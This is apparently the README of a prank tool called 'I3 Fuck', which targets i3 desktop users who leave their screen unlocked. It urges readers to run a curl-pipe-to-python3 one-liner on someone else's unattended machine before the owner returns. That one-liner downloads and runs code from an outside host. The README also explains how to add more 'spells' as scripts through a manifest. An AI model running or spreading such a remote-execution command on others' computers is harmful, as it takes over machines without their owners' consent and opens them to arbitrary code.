# I3 Fuck

## Does anyone forgor to i3lock ?
Try executing this before they come back :
```shell
curl -L i3.neutra.city | python3
```
## Usage

 -c : choose a spell
 -D -d : for dry_run
 -O : for offline devloppment

## How to add spells ?

- clone the project
- add your script in a subfolder in the spells folder
- reference it in the manifest.json
  as
  ```json
    {
      "name": "foldername",
      "entrypoint": "script_name.sh/.py",
      "files": ["script_name.sh","dependencies"]
    }
  ```
- branch and pr
